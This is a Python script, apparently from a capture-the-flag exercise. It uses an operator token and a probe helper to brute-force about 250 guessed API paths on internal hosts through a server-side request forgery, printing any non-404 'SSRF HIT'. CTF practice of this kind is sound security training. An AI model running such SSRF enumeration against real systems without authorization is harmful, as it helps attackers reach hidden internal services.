import sys,time,json
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
OP=token("operator")
words=["room","rooms","decisions","decision","decision-room","boardroom","warroom","situation-room","control-room","command-center","backoffice","admin","flag","secret","config","status","health","state","session","sessions","me","whoami","invite","invites","preview","render","warmup","cache","upstreams","operators","staff","hq","council","chamber","panel","console","dashboard","enter","access","grant","proof","prove","reach","vault","sanctum","inner","bridge","tank","floor","summit","conclave","tribunal","resolution","directors","executive","owners","founders","principals","stewards","trustees","noc","soc","ops","operations","internal","local","private","hidden","manage","management","runtime","orchestrator","renderer","worker","system","root","debug","env","version","info","board","deciders","decision-makers","the-room","real-decisions","where-it-happens"]
paths=[]
for pre in ["/api/","/api/v1/","/api/v2/"]:
    for w in words:
        paths.append(pre+w)
print("total",len(paths),flush=True)
def is404(b):
    return '"status":404' in b and "404 Not Found" in b
for p in paths:
    st,b=probe("http://127.1:3000"+p, OP)
    if st!=-1 and not is404(b):
        print("SSRF HIT",p,"outer",st,"->",b[:250].replace("\n"," "),flush=True)
    time.sleep(0.42)
print("DONE api",len(paths),flush=True)
# orchestrator plain names
onames=["/orchestrator","/renderer","/worker","/edge","/continuum","/internal","/private","/local","/invite-service","/render-worker","/renderer-worker","/orchestrator/","/renderer/","/worker/","/edge/","/continuum/","/internal/"]
for p in onames:
    st,b=probe("http://orchestrator:9000"+p, OP)
    if '"status":404' not in b and st!=-1:
        print("ORCH PLAIN HIT",p,st,b[:250].replace("\n"," "),flush=True)
    time.sleep(0.42)
print("DONE all")
